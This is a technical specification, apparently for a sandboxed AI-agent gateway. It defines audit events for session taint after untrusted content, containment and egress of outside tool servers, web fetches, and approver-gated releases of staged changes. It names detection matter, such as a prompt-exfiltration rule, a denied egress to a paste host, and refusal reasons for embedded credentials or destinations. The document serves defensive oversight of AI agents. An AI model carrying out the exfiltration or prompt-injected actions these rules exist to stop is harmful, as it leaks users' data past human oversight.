`GAS_PROJECT_MEMORY_REF` (`pinned_by` `work_start` or `work`) taints the
session when it starts, before its first turn lease (reason `project_memory`),
and a GAS memory block in a request's system prompt that the record does not
account for, byte for byte, taints it (reason `project_memory_unrecorded`).
Both rows have `tool` `null`, `source_class` `project_memory` and the
memory's `digest`. A GAS skills list (`shared/skills.js`) in a system prompt
that the record does not account for taints it the same way (reason
`skills_unrecorded`, `source_class` `skills`); the set the record names was
pinned by the operator and screened, and taints nothing. The developer's
skills (`shared/developer_skills.js`) taint as memory does: a set the record
says loaded a project skill from a commit nobody named by
`GAS_PROJECT_MEMORY_REF` taints the session when it starts (reason and
`source_class` `project_skills`, the list's `digest`), and a developer skills
list the record does not account for taints it (reason
`developer_skills_unrecorded`, `source_class` `developer_skills`). Personal
skills, allowlisted by digest, taint nothing. The standalone inference proxy and the stdio connector
have no cap and write no `axis.taint`; the stdio connector refuses to start
on a launch record of memory or project skills nobody named, and the launcher does not plan
one (`scripts/harness_launch.mjs`).
`taint` carries the session's taint so far (`taint_id`, `generation`, how many
results have tainted the session, `since_turn`, `reasons`, `tools`,
`rule_ids`, the newest 16 `digests`, and `evidence`: per
tainting result, newest 8, its `tool`, `source_class`, `digest`, `reasons`,
`consult_reason` (why DefenseClaw did not answer, with `consult_unreachable`
only) and the background classifier's verdict, `flagged` \| `no_flag` \|
`no_answer`, or `null` when it did not run), the result that caused this row (`turn`, `tool`,
`source_class`, `digest`, `withheld`, its own `reasons`), and `narrowed`: the
turn lease that was retired and the one minted in its place, or `null` when
the turn and its siblings were already within the cap (ExecuteLocal or
narrower, no egress). When only siblings were over it, `from` and `to` are
`null` and `siblings` lists each that ended: `from` (its lease), `label`,
and `to` (the lease its row was admitted again with under the cap, or
`null`).
The retire keeps a lease of the turn that froze an export, as the turn's end
does (§3.16): `narrowed.kept` names those, and is absent when nothing was
kept. A narrowed turn is held: it acts ReadOnly and is submitted to the approver,
whose `axis.approval.pending` row carries the same taint summary.

An approver who approves a held turn with `clear_taint` (`gas-approve approve
<id> --clear-taint <reason>`) lifts the taint until the next result that
taints: that row has `cleared` (`by`, `reason`, `turn`, `approval_id`, `at`),
and is written only once the lease the approval grants is minted. An approval
of a held turn or a plan is `stale`, and neither clears nor mints, when a
result has tainted the session since its `axis.approval.pending` row (a newer
`generation`): the approver decided on a taint that is no longer the
session's.
The next tainting result's row has `retainted_after`, the clear it ended, and
`cleared` back to `null`. Carries the §10 lineage fields of the lease acting
when the row was written. Never the content.

Every row also has `wrote` (true once the session, tainted, ran a call that
could change the work's files: a lease wider than ReadOnly; false again after
a clear and a new taint) and `conversation_id` (the harness conversation the
launcher named, `GAS_HARNESS_CONVERSATION_ID`, or `null`). The row written
when `wrote` turns true has `wrote_on`, the lease of that call, and
`narrowed` `null`. While `wrote` is true, every row has `wrote_base`: the
lease that call's lease was seeded from, whose directory no call writes
again, or `null` when the gateway did not seed it; and `wrote_at`, when that
call was marked (epoch seconds), which orders sessions' writes. With
`GAS_TURN_STAGING` on, it also has `wrote_generation`: the work's staged head
generation then (`null` before the head was taken, since the head is then
made from a lease's copy those writes may be in). An approver's view of
the work's changed files starts there (§3.12).

**Taint lasts the work** (`GAS_WORK_TAINT`, on by default;
`shared/work_taint.js`). When a session binds its work-root, a new session,
a resume or a subagent, the gateway reads the work's `axis.taint` rows by
`campaign_id` (through the broker, `taint.history`): each session's newest row,
since every row carries the session's whole taint so far. A session counts toward
the work's taint while its newest row there has `cleared` `null`, unless it
was lifted: a later session that named it in its own first row was then
cleared, and it has written no uncleared row since. It counts for the new
session only where its content can reach it: through the files when its
`wrote` is not `false`, through the conversation when its `conversation_id`
is the new session's, or either is `null`. If any session counts, the
new session starts tainted, before its first turn lease, and writes a row
with `reasons` `["inherited"]`, `turn` the current turn, `narrowed` `null`,
and `inherited`: each session it inherited from, with its `session`,
`carried_by` (`files`, `conversation`, or both),
`taint_id`, `reasons`, `tools`, `rule_ids`, newest 4 `digests` and newest 4
`evidence` (`tool`, `source_class`, `digest`, `reasons`). `tools`, `rule_ids`
and `digests` add theirs. An approver's clear of that session lifts each
session `inherited` names. A history the ledger cannot give (a read error, or
more than 5,000 sessions with a row) taints the session with `reasons`
`["work_taint_unreadable"]` and no `inherited`. A clear never widens a session
that is still running; it changes what later sessions start with. The stdio
connector refuses to run on a tainted work (exit 2).

```json
{
  "event": "axis.taint",
  "taint": {
    "taint_id": "6f0c…", "since_turn": 1, "reasons": ["consult_veto"],
    "tools": ["mcp__axis__run"], "rule_ids": ["AMD-PROMPT-EXFIL"], "digests": ["sha256:9b1e…"],
    "turn": 1, "tool": "mcp__axis__run", "source_class": "workspace", "digest": "sha256:9b1e…",
    "withheld": true,
    "narrowed": { "from": { "lease_id": "L104", "envelope": "WriteCapable", "egress": [] },
                  "to": { "lease_id": "L105", "envelope": "ReadOnly", "held": true } }
  }
}
```

### 3.6 `axis.outside_tools` (unified gateway, `GAS_MCP_SERVERS`)

One row per outside MCP server when the servers start, and one per tool it
withdraws later (`gateway/outside_mcp.js`). They start with the gateway, or,
with a session door (`GATEWAY_SESSION_DOOR`), once the session's user is bound
there, so the rows name that user (`identity.uid`). `outside` carries `server`,
`trusted`, `offered` (each `tool`, `offered` name on the gateway's `/mcp`,
`digest` of its definition), `refused` (each `tool`, `digest`, `reason`:
`rules`, `rules_unreachable`, `classifier_flag` or `name`, and `rule_ids`), or
`error` when the server could not be reached or was not started, and
`containment`, how it runs (`shared/outside_containment.js`):

| `mode` | Meaning | Other fields |
|--------|---------|--------------|
| `launcher` | A stdio server, contained: the launcher started it as its own account, under its own AXIS policy, in its own cgroup | `instance`, `account`, `uid`, `policy_digest` (the server's composed policy), `entry_digest` (what runs, and how it is held), `state` (its state folder), `network` (`none` \| `proxy`), `hosts`, `limits` (`tasks`, `memory_mb`, `cpus`), `env` (the names of its variables, never their values) |
| `none` | A stdio server whose entry says `"contain": false`: it runs beside the gateway, as its user (refused under `GAS_PROFILE=production`) | |
| `refused` | Not started: it cannot be contained here, or the launcher refused it | `problems`, each a sentence |
| `remote` | An HTTP server: nothing of it runs here | `origin` |

A withdrawal row has `withdrawn`: `tool`, `offered`, the `digest` offered, the
`now` digest (or `null` when the server no longer lists it), `why` (`changed`
\| `removed`). Lineage fields only once the session has a lease. Never a
definition.

A server whose entry says `"auth": "person"` is reached with the token of the
session's user (`shared/person_auth.js`), so its row comes once the session
door has named that user, and carries `auth: "person"` and `uid`, the uid the
kernel named. When that user has not signed in to it, the row has
`signin_required: true` and `error: "signin_required"`, and nothing is
offered. `error` is `needs_session_door` or `no_credential_proxy` when the
gateway cannot connect a person server at all. Never a token, nor a digest of
one.

```json
{
  "event": "axis.outside_tools",
  "outside": {
    "server": "qa", "trusted": false,
    "offered": [{ "tool": "ask", "offered": "qa__ask", "digest": "sha256:5d1c…" }], "refused": [],
    "containment": { "mode": "launcher", "instance": "9c41d2e0", "account": "gas-mcp-qa", "uid": 993,
      "policy_digest": "sha256:0b7e…", "entry_digest": "sha256:a2f9…", "state": "/var/lib/gas-mcp/qa",
      "network": "none", "hosts": [], "limits": { "tasks": 256, "memory_mb": 2048, "cpus": 2 }, "env": ["QA_REGION"] }
  }
}
```

### 3.7 `axis.outside_call` (unified gateway, `GAS_MCP_SERVERS`)

One row per call to an outside tool. `call` carries `server`, `tool`,
`offered`, `tool_use_id` (the harness's id for the call, as on `axis.toolcall`;
its result's `llm.ingress` row has the same id), `tainted` (the session was
tainted at the call), `args_digest`,
`args_chars`, `decision` (`sent` \| `refused` \| `failed`), `reasons`
(`tainted` for a server not marked trusted in a tainted session, `data_rule`,
`rules_unreachable`, `withdrawn`, `unknown_tool`, `too_large` refuse it, and
`not_granted` for a tool the lease no longer covers or a stale, unavailable
or revoked grant at dispatch;
`rules_unavailable`, `rules_off` are recorded on a call that went out;
`result_too_large` on one whose result, longer than 1,048,576 characters, was
not passed on), `rule_ids` (DefenseClaw's data rules that matched), and, once
sent, `result_digest`, `result_chars`, `is_error`, `latency_ms`. Never the
arguments or the result.

With `GAS_ROW_DESTINATIONS=on` and a catalog whose rows name `tools`, two more
reasons refuse a call: `not_in_row` (no lease of the turn has rows that all
name the tool, and no approver added it) and `destination_held` (a
destination was held and not approved, or the destination was malformed).
An approver adds only the reviewed tool, under a row that grants it and is not
`require_approval` (such a row is never offered): the approval is recorded
with the broker (`axis.approval.recorded` with `tool`, §3.12), which then
grants that tool under each turn lease of the session, `by` `approved_row`,
without asking again, while the row's grant is unchanged, the session's work
root is live and the record is under 24 hours old. It counts only for the
session it was given in, not for a later one on the same work. A yes given
before the session read untrusted content does not count while it is tainted:
the approver is asked again and shown the taint, and that yes counts until
more untrusted content is read. No lease is minted for it. The yes counts once
the gateway that asked takes it (`axis.approval.used`, `use` `outside_tool`):
one that comes after the gateway stopped waiting (`GAS_HOLD_WAIT_S`, when the
request also ends at the approver), or that another approver's no overruled,
grants nothing. A yes the broker did not record is refused, with
`widen_recorded` `false`.
After two refusals to add the same tool in a turn, its call
is refused without asking, with `widen_decision` `refused_this_turn` and no
`widen_approval_id`. A held destination the approver approved passes for the
rest of the turn on that tool, row and lease under the same policy and taint.
The row then also carries `turn` (at admission),
`lease_id`, `label` (its row) and `by` (`turn`, `sibling` or `approved_row`)
for the lease that admitted it; `widen_row`, `widen_approval_id` and
`widen_decision` when it was put to the approver for a row (`widen_recorded`
`false` when the broker had no record of the yes); and, when a
destination was held, `held` (`arg`, the argument; `reason`:
`destination_not_from_user` for a destination argument,
`embedded_destination_not_from_user` for an e-mail address or URL in another
argument (`GAS_EMBEDDED_DESTINATIONS`); and `value_digest` of the first),
`destination_count`, `destination_approval_id` and `destination_decision`. Never
the held value. A call to a person server also has `auth: "person"`
and `uid`; one that went without the person's token is `failed` with `reason`
the credential proxy's (`signin_required`, `lease_not_active`,
`uid_mismatch`, ...).

### 3.8 `axis.outside_stop` (unified gateway, contained `GAS_MCP_SERVERS`)

One row when a contained stdio server stops, from the launcher's report. The
launcher first closes the server's stdin; a server that exits on EOF lets AXIS
tear its sandbox down. One that does not gets SIGINT, and then the cgroup is
killed. `stop` carries `server`, `instance`, `by` (`gateway` when the gateway
stopped it, `exit` when it exited on its own, `too_large` when it wrote a line
past 8 MiB), `processes` (how many were in its cgroup when the stop began, AXIS
and its monitor included), `axis_end` (`exited` with its server, `interrupted`
by the SIGINT, or `killed` with the cgroup), `left` (each process still in the
cgroup when it was killed: `pid`, `uid`, `comm`; at most 32), `killed` (how
many those were), `exit_code`, `exit_signal`, and `error` when the cgroup
would not empty. A daemon the server started in a session of its own is in
`left`. A gateway that dies cannot write the row; the launcher still stops the
server when its connection drops, and logs it (`journalctl -u
gas-mcp-launcher`).

```json
{
  "event": "axis.outside_stop",
  "stop": { "server": "hostile", "instance": "77ab01c3", "by": "gateway", "processes": 4, "axis_end": "exited",
            "left": [{ "pid": 48112, "uid": 972, "comm": "node" }], "killed": 1, "exit_code": 0, "exit_signal": null }
}
```

### 3.9 `axis.outside_egress` (unified gateway, contained `GAS_MCP_SERVERS` with `hosts`)

One row per decision of AXIS's proxy for a contained server whose entry names
`hosts`, as AXIS logged it. `egress` carries `server`, `instance`, `decision`
(`allowed` \| `denied` \| `failed`, the last when the proxy could not connect,
or refused a name that resolved to a private address), `host` and `port`
(`null` for `failed`), and `detail` (AXIS's own words, at most 300
characters). Only AXIS writes the lines these come from: the server writes
MCP to a pipe of its own.

```json
{
  "event": "axis.outside_egress",
  "egress": { "server": "issues", "instance": "3e0f5a91", "decision": "denied", "host": "paste.example", "port": 443,
              "detail": "binary=, reason=no matching network policy" }
}
```

### 3.9.0 `axis.desk_mcp` (unified gateway, `GATEWAY_SESSION_DOOR`)

One row per add, remove or refusal of a desk user's own HTTPS MCP server at
the session door (`gateway/desk_mcp.js`), and one per server on that user's
list that was not loaded when the session started. A refusal by the door
itself (root, another account) is an `axis.session_door` row instead.
`desk` carries:

- `action` (`add` \| `remove` \| `load`), `uid` and `user` (the kernel's),
  `mid_session` (the session had started), `profile` (`production` \| `dev`);
- `decision`: `added` (offered now), `saved` (offered when the session
  starts), `saved_not_offered` (saved, but it could not be connected; `reason`
  says why, such as `secret_missing`), `removed`, or `refused`;
- `reason` for a refusal: `session_tainted` (ever tainted in this session, a
  cleared taint included), `session_had_egress` (a lease of this session named
  egress), `no_allowlist`, `origin_not_allowed`, `defenseclaw_refused`,
  `defenseclaw_no_answer`, `this_machine`, `private_not_allowed`,
  `unresolved`, `bad_url`, `bad_name`, `bad_headers`, `header_values_here`,
  `cannot_be_trusted`, `operator_only`, `operator_server`, `already_listed`,
  `too_many`, `not_listed`, ...; a refusal from the gate just before its tools
  were offered has the gate's reason;
- `server`, `origin`, `header_names` (never a value), `entry_digest` (its
  name, URL and header names), `entry_verdict` (`clean` \| `no_answer`, what
  DefenseClaw said of the entry), and, once connected, `offered` and
  `refused_tools` (`tool`, `reason`; `rules_no_answer` is a tool refused
  because DefenseClaw gave no answer for a mid-session add).

The server's tools have their own `axis.outside_tools` row, with `desk: true`.

```json
{
  "event": "axis.desk_mcp",
  "desk": { "action": "add", "uid": 1001, "user": "alice", "mid_session": true, "profile": "production",
            "decision": "refused", "reason": "session_tainted", "server": "docs", "origin": "https://docs.example.com",
            "header_names": ["Authorization"], "entry_digest": "sha256:9a1e…" }
}
```

### 3.9.1 `axis.fetch.intent`, `axis.fetch` (unified gateway, a catalog `web` row)

WebFetch (`gateway/web_fetch.js`). `axis.fetch.intent` is written once
every check has passed, before the GET leaves; `axis.fetch` records how
the call ended, refused calls included, so a URL that left has both. A
later `start` reads the body this session already fetched and writes
`axis.fetch` only (`from_cache: true`): nothing is sent.
`fetch` carries `tool_use_id` (the harness's id for the call; its result's
`llm.ingress` row has the same id), `tainted` (the session was tainted at the
call), `lease_id` and `host` (the lease whose `web` item allowed the fetch,
and the host of the URL), `route` once a lease was chosen (`by`: `named`,
the row the call gave as `authority`; `routed`, the least privileged lease
of the turn that holds the item, here a sibling's; `turn`, that lease being
the turn's own; and `label`, its row), `url_redacted` (the URL's first 512 characters,
redacted as a command is, §4 `command`; decoded first where its escapes
hide something redaction masks), `url_digest`, `url_chars`,
`decision` (`admitted` on the intent; `sent` \| `refused` \| `failed`),
`reasons` (`no_fetch`, `name_a_row` (two leases of the turn hold the item
and neither is below the other), `unknown_row`, `ambiguous_row`,
`row_not_held` (the row named is not in the catalog; `authority` is a
string of digits that is also another row's label; the turn holds no lease
for it with the item), `empty`, `too_long`, `control_chars`, `not_a_url`,
`credentials`, `credential`, `not_https`, `ip_address`, `encoded_path`, `not_text`,
`not_listed`, `tainted`, `session_limit`, `data_rule`, `rules_unreachable`,
`no_approver`, `not_approved` refuse it, the last two after what held it:
`confirm`, `row`; `lease_changed` refuses one whose lease ended, or whose
turn moved to another lease, while it was checked or held;
`too_many_redirects`; `rules_unavailable`, `rules_off` are recorded on a
URL that went out), `rule_ids` (DefenseClaw's data rules that matched),
`consult` (`class`, `policy_digest`), `approval` once it was held
(`approval_id`, `held_for`, `decision`, `approver`), and, once sent,
`trusted` (the page does not taint by origin), `content_type`, `hops`
(redirects as `{from_host, to_host, status}`), `result_digest` and
`result_chars` (of the text returned, which is what `trusted` is keyed on),
`page_digest` (of the whole fetched body; the cut note names it), `start`
(the character offset this result begins at), `page_chars` and `cut: true`
when this result was cut short of the rest of the page, `from_cache: true`
when the body was one this session had already fetched, `past_end: true`
when `start` was at or past the end and the model was told so in GAS's own
words, and `latency_ms`; on `failed`, `reason` (what the site or the
network said; the model is told only GAS's own wording). Never the page.

```json
{
  "event": "axis.fetch",
  "fetch": { "tool_use_id": "toolu_01Ab", "tainted": false, "lease_id": "6f1c…", "route": { "by": "routed", "label": "Research" },
             "host": "docs.python.org",
             "url_redacted": "https://docs.python.org/3/library/asyncio.html", "url_digest": "sha256:…", "url_chars": 48,
             "decision": "sent", "reasons": [], "rule_ids": [], "consult": { "class": "clean", "policy_digest": "sha256:…" },
             "trusted": true, "content_type": "text/html", "hops": [], "result_digest": "sha256:…", "result_chars": 1842,
             "latency_ms": 210 }
}
```

### 3.9.4 `axis.search.intent`, `axis.search` (unified gateway, a catalog `search` row and `GAS_WEBSEARCH_KEY_FILE`)

WebSearch (`gateway/web_search.js`). `axis.search.intent` is written once
every check has passed, before the query leaves; `axis.search` records how
the call ended, refused calls included, so a query that left has both.
`search` carries `tool_use_id` (the harness's id for the call; its result's
`llm.ingress` row has the same id), `tainted` (the session was tainted at the
call), `lease_id` and `provider` (the lease whose `search` item allowed the
search, and the host it names), `route` (as on `axis.fetch`, §3.9.1),
`query_redacted` (the query's first 512
characters, redacted as a command is, §4 `command`), `query_digest`,
`query_chars`, `decision` (`admitted` on the intent; `sent` \| `refused` \|
`failed`), `reasons` (`no_search`, `name_a_row`, `unknown_row`,
`ambiguous_row`, `row_not_held` (as on `axis.fetch`), `empty`, `too_long`, `control_chars`,
`url`, `credential`, `session_limit`, `data_rule`, `rules_unreachable`, `no_approver`,
`not_approved` refuse it, the last two after what held it: `confirm`, `row`,
`tainted`; `lease_changed` refuses one whose lease ended, or whose turn moved
to another lease, while it was checked or held; `rules_unavailable`,
`rules_off` are recorded on a query that went out), `rule_ids` (DefenseClaw's
data rules that matched), `consult` (`class`,
`policy_digest`), `approval` once it was held (`approval_id`, `held_for`,
`decision`, `approver`), and, once sent, `results`, `urls` (the results'
links), `result_digest`, `result_chars`, `dropped` (results not passed on,
counted by reason: `not_https`, `credentials`, `ip_address`, `provider_link`,
`not_a_url`, `url_too_long`, `off_sites`, `over_count`, `over_size`),
`ignored_fields` (what of the provider's answer was not read, a summary among
them) and `latency_ms`; on `failed`, `reason`. Never the results' text.

```json
{
  "event": "axis.search",
  "search": { "tool_use_id": "toolu_01Ab", "tainted": false, "lease_id": "6f1c…", "provider": "api.search.brave.com",
              "query_redacted": "asyncio gather timeout", "query_digest": "sha256:…", "query_chars": 22,
              "decision": "sent", "reasons": [], "rule_ids": [], "consult": { "class": "clean", "policy_digest": "sha256:…" },
              "results": 1, "urls": ["https://docs.python.org/3/library/asyncio.html"], "result_digest": "sha256:…",
              "result_chars": 131, "dropped": { "not_https": 1 }, "ignored_fields": ["summarizer"], "latency_ms": 412 }
}
```

### 3.8 `axis.harness.conversation`

Once per session, when the broker has bound the work-root and the launcher
named the harness's conversation (`GAS_HARNESS_CONVERSATION_ID`,
`shared/work_conversation.js`). `harness` (`claude-code`), `conversation_id`
(the harness's own id, Claude Code's `--session-id`), `resumed` (this work's
conversation was continued, not started), and the session lineage fields of
§3.1. Only the id: the conversation stays in the harness's store. The same id
is `harness.conversation_id` on each call and model request (§4, §6.2).

### 3.9 `axis.workspace_seed`

A turn lease's directory started as a copy of its work's latest one
(`tool_plane/workspace_seed.js`). `lease_id` (the new lease),
`source_lease_id`, `source_synced`, `files`, `bytes`, `digest` (of the names,
sizes and content hashes copied), `skipped`, `refused` (why nothing was copied
when a source was named), `sync_error` when the source could not be synced
first, `head_before` (the work's head as this seed found it, null before the
first) and `head_advanced` (whether the head now names this lease). Lineage
fields of the acting lease. Never content. A source that did not sync
(`source_not_synced`), whose sandbox is gone before it did, also when the
gateway was restarted on host AXIS (`source_lost`, `sync_error`
`sandbox_lost`), whose host AXIS calls or commands still run
(`source_busy`; for a subagent's first lease, the calls of the gateway that
delegated) or that could not be copied, or
whose seed failed (`copy_failed`, with `sync_error` the failure) stays the
work's head, so the next turn's lease is seeded
from it again, and the calls of this lease are blocked
(`block_reason=workspace_not_seeded`) instead of running without the work's
files. A copy of another lease's files (a head other than the work-root, or
a carried child's old lease) first records that the new lease depends on
that lease (§12); when that cannot be recorded, nothing is copied:
`dependency_not_recorded`, with `sync_error` the reason (for a source whose
work no longer stands, `dependency_not_active (<lease_id>)`). After a stop
of a lease the head holds work from, no later turn is seeded from it. With
`GAS_TURN_STAGING=on` and a released head, the new lease starts instead from
the work-root's own files (`source_lease_id` the root, `stopped_source` the
head lease passed over), staging brings it up to the released head before its
first call, and the work's head moves to it. While the staging still holds
the stopped work that call is blocked; the developer discards the staging
first. What was released before the stop stays. The head remembers which
lease's files it was first taken from: when their work was stopped too, or
that is not known, or without staging, an operator starts new work
(`AXIS_NEW_WORK`).

### 3.9.2 `axis.project_in`, `axis.project_out`

A developer's checkout came into the work-root at the session door, or files
of the work head went out to it (`gateway/project_door.js`). `lease_id` (the
work-root for `in`, the head lease for `out`), `files`, `bytes`, `digest` (of
the names, sizes and content hashes moved), and for `in` `skipped`. An `out`
to a new directory (`session_door.mjs project review --into DIR`) has
`purpose` `review`; a pull has none. An `out` of a tainted work that GAS's
automatic check let through (the catalog's `tainted_exits.pull` or `review`)
has `auto_check`: what the release check records, with `generation` (the
staged head checked) and `base_generation` (the head the tainted changes
began on). Lineage fields of the session. Never content.

### 3.9.3 `axis.project_landed`

What one pull did in the developer's checkout, as the session door's client
reports it after the pull (`gateway/project_client.js`; `POST
/session/project/landed`). `reported_by` is `client`: the gateway checks the
receipt's shape, not its truth. `lease_id` (the head lease pulled from),
`written`, `removed`, `kept` (conflicts not reported before: the checkout's
file was left as it was), `reasons` (a count per conflict reason:
`changed_in_checkout`, `exists_in_checkout`, `deleted_in_checkout`,
`path_blocked`, `hooks_path`, `hook_config`, `git_config`), and
`written_digest`, `removed_digest`, `kept_digest` (sha256 of the sorted
names, with each written file's hash and each conflict's reason; null for an
empty list). Sent for each pull that wrote, removed, or found a conflict not
reported before. Lineage fields of the session. Never names or content. The
receipt's `kept_paths` (each newly kept file's `path` and `reason`, at most
`kept` of them) is not recorded: the gateway tells the agent those files did
not land in its next tool result. It accepts only the reasons above and paths
eligible to leave the work that were offered by a manifest or received in the
initial checkout import. On resume, the gateway can recover the initial paths
from the original work tree when it is still available.

### 3.9.6 `axis.staging.*` (unified gateway, `GAS_TURN_STAGING=on`)

A turn's leases share one staging copy of the work, and only a release moves
the head the developer pulls (`gateway/staging_plane.js`,
`shared/turn_staging.js`). Each event carries lineage fields of the session,
`identity`, and counts, generations and digests of paths (`digest`: sha256
of the sorted paths), never names or content. Commits (and restores, which
are commits too) have ids (`c…`); the staging and the head keep, for each
path, the commit that last wrote it. Where an event attributes files one by
one, it lists them as `{ listed: [{ path, commit }], unlisted? }`: `path` the
sha256 of that one path, `commit` a commit id or null for what the head
started with, at most 200, `unlisted` counting the rest.

- `axis.staging.head`: the work's head was first taken from a lease's copy:
  `lease_id`, `generation` (0), `files`, `digest`.
- `axis.staging.bring_up`: a lease was brought up to its turn's staging
  before a call: `lease_id`, `staging_id`, `base_generation`, `via` (`host`:
  written into the host's copy, or `inbox`: files and a manifest in its
  `inbox/staging/<n>/`, applied by the apply program, which runs as a call of
  that lease, `axis.toolcall` with `tool.name` `staging_apply`), `writes`,
  `deletes`, `digest`, and `depends_on`: the other leases whose unreleased
  work the staging holds, each recorded as a dependency of this lease (§12)
  before anything of theirs is written. A bring-up that failed carries
  `refused` (why) instead, and the call is blocked
  (`block_reason=workspace_not_seeded`, the reason starting
  `staging_not_brought_up`). When one of those leases was stopped, `refused`
  is `dependency_not_active` with `dependency` naming it, nothing is written,
  and the call is blocked with `block_reason=dependency_not_active`; when the
  dependency could not be recorded (`no_dependency_writer`,
  `store_unavailable`), it is `staging_not_brought_up`.
- `axis.staging.commit`: a call on a lease of a `publish` row committed into
  the staging: `lease_id`, `staging_id`, `commit_id`, `files`, `digest`,
  `replaces` (per path, the commit whose version it replaced), and `tainted:
  true` when the session was tainted, which marks the staging.
- `axis.staging.commit_refused`: it did not: `lease_id`, `staging_id`,
  `reason` (`changed_in_staging`: a path changed in the staging since the
  lease's copy was brought up, with `files`, `digest` and `saved`, the id of
  the backup that keeps the lease's versions; `changed_during_commit`;
  `not_synced`: the lease's files did not come back from the sandbox;
  `commit_failed`).
- `axis.staging.undo`: a call on a lease of a `local` row changed files its
  copy was brought up to, and they were written back to those versions:
  `lease_id`, `staging_id`, `backup` (the id that keeps the lease's
  versions), `files`, `digest`, `via` (`host` or `inbox`, as for a bring-up),
  and `tainted: true` when the session was tainted, which the backup keeps.
  `refused` instead of `via` when they were not written back yet (they are
  before that lease's next call): why, `not_synced` (the call's files did
  not come back from the sandbox; no backup yet) or `undo_failed`.
- `axis.staging.restore`: the `restore` tool put a backup into the turn's
  staging: `staging_id`, `backup`, `kind` (`undo` or `refused_commit`),
  `lease_id` (the lease of the `publish` row it was restored under),
  `commit_id`, `files`, `digest`, `replaces`, and `tainted: true` when the
  staging is marked by it.
- `axis.staging.restore_refused`: `staging_id`, `backup`, `kind`,
  `lease_id`, `reason` (`changed_in_staging`: the staging changed one of its
  files since the backup, with `files` and `digest`; `missing_content`;
  `lease_revoked` for the caller, original source or work;
  `no_staging`). A restore refused for its row (`not_a_publish_row`,
  `row_not_held`, `no_publish_row`, `name_a_row`, `unknown_row`) or an
  unknown backup is in the tool result only.
- `axis.staging.fence` (writer only): the broker authorized this candidate
  under the work lock, ordered against revocations. `lease_id` (work),
  `staging_id`, `generation`, `digest` (the candidate head and its authority
  context, not a list of paths), `asking` (null for the developer), `sources`
  (lease ids including backup sources), `writers` (publishing leases), `rule`
  (effective approver rule), `authority` (the authority log position it was
  ordered at, §17). A fence alone is not evidence that the head
  rename succeeded; see `axis.staging.release`.
- `axis.staging.release`: a release that moved the head or did not need to:
  `staging_id`, `by` (`agent`, the `release` tool, or `developer`, the
  session door), `outcome` (`released`, `nothing_to_release`, or `stale_base`:
  the head had moved on and its changes came into the staging), `generation`,
  `files`, `digest`; released, `attribution` (per path, the commit that wrote
  it). One that was approved also carries `approval_id`, `approved_by`,
  `approved_role` (`requester`: the session's developer, on the requester
  socket; `developer`: the session's developer, at the session door, under
  `GAS_PROFILE=dev`; `approver`), `changes_digest` (what they were shown),
  `cleared_mark: true` when it cleared the staging's mark, and
  `cleared_taint: true` when, under `GAS_PROFILE=dev`, it also cleared the
  session's taint (an `axis.taint` row with `cleared` naming the approval,
  as `--clear-taint` writes). One the catalog's `tainted_exits.release`
  (`auto_check`) let through without a person has `approved_by` and
  `approved_role` `auto_check`, no `cleared_taint`, and `auto_check`: `pass`,
  `files`, `scan_findings`, `advice_class`, `flagged`, `unread`, `truncated`
  (`gateway/exit_check.js`; counts, never names or content).
- `axis.staging.release_held`: a release of a marked staging (one committed
  to while the session was tainted), any release while the session is
  tainted, or any release while an approver holds the work's releases, went
  to the approver instead (`axis.approval.pending` with `kind` `release`):
  `staging_id`, `by`, `approval_id`, `generation`, `files`, `digest`,
  `changes_digest`, `marked: true` for a marked staging, `hold_id` while the
  work is on hold, and `approver: "none"` when, under `GAS_PROFILE=dev`, no
  approver service took it and it waits for the developer at the session
  door alone (then there is no `axis.approval.pending`; never under a hold,
  which only an approver decides). When the catalog's automatic check ran
  and did not pass, it and its `axis.approval.pending` carry `auto_check` as
  above, with `pass: false` and `why` (which names no rule and no path).
  While releases the automatic check let through are on the head, what a
  person is shown, and `changes_digest`, run from the generation a person
  last approved (the pending row's `changes.base_generation`), not from the
  head; an approval of less than the head holds when it lands clears no
  taint, and a release that needed no approval does not move that
  generation. Its decision is applied when it comes: an `axis.staging.release` as above, or
  an `axis.staging.release_refused`.
- `axis.staging.release_refused`: `staging_id`, `by`, `reason` (`conflict`,
  `missing_content`, `lease_revoked` with `not_live`: `turn` when the agent's
  turn lease is no longer live, `work` when the work was revoked or authority
  is unavailable, `source` when a changed path lacks verified authority,
  including after approval; for a held release, `no_approver`, `changes_unread`,
  `denied`, `expired`, `unavailable` (the approver could not be reached),
  `approval_stale` (the staging changed after the approver was shown it),
  `decision_stale` with `changed` (`taint`: the session's taint, by its id
  and generation, or `approver_rule`: the approver rule of the rows that
  committed into it, changed after it was asked; the decision lands nothing
  and clears no taint),
  `held` (approved, but the work is on hold and the approval was not an
  approver's under that hold: asked before it, or the developer's),
  `no_staging` or `release_failed`, with `approval_id` once asked),
  `generation`, `files`, `digest`, and
  `held: true` while the work is on hold.
  An agent's `adopt` while its turn lease is not live is refused with no
  event.
- `axis.staging.park`: the session ended (`reason` `session_end`) with changes
  no release took: `staging_id`, `turn` (the last turn that carried it on),
  `files`, `digest`. A later turn of the same session carries the staging on,
  and is not a park.
- `axis.staging.adopt`: the `adopt` tool took a parked staging on:
  `staging_id`, `from_session`, `from_turn`, `files`, `digest`. One refused
  because a lease that committed its changes was minted under a lease no
  longer live, or after the work was revoked, carries `refused`
  (`lease_revoked`), `not_live` and `revoked`, as for `release_refused`,
  instead of `files` and `digest`; one refused because the asking turn's lease
  is not live is in the tool result only.
- `axis.staging.discard`: the developer set a staging aside at the session
  door: `staging_id`, `by`, `files`, `digest`.
- `axis.staging.export`: the developer took a backup's files at the session
  door: `backup`, `kind`, `by` (`developer`), `files`, `digest`.
- `axis.staging.hold`: an approver put the work's releases on hold
  (`gas-approve hold`): `hold_id`, `by` (the approver), `approver_uid`,
  `approver_source` (`kernel` or `claimed`), `reason`. From then
  on every release of the work is held for an approver, and lands only on an
  approver's approval asked under this hold. Written under the work's
  release lock before the approver is told it took.
- `axis.staging.unhold`: an approver lifted it (`gas-approve unhold`):
  `hold_id`, `by`, `approver_uid`, `approver_source`, `reason`, `held_by`
  (who put it). It lands nothing by
  itself.

With `GAS_TURN_STAGING=on`, an unnamed `run` or file call in a turn with
siblings is routed as `route` on `axis.toolcall` says (`by: "routed"` and the
row's label), or refused before anything is asked or run (`name_a_row`, in
the tool result only).

### 3.9.5 `axis.pull_request.intent`, `axis.pull_request` (unified gateway, a github row with `repo.pull_request`)

`open_pull_request` (`gateway/pull_request.js`). Each pull request is held
for the approver (`axis.approval.pending` and `decided`, kind
`pull_request`, with `pull_request` `repo`, `base`, `head`, `head_sha`,
`digest`; the approver is shown the title, body and commit whole, and
approves by `digest`, which binds the commit too).
`axis.pull_request.intent` is written once it is approved, before the
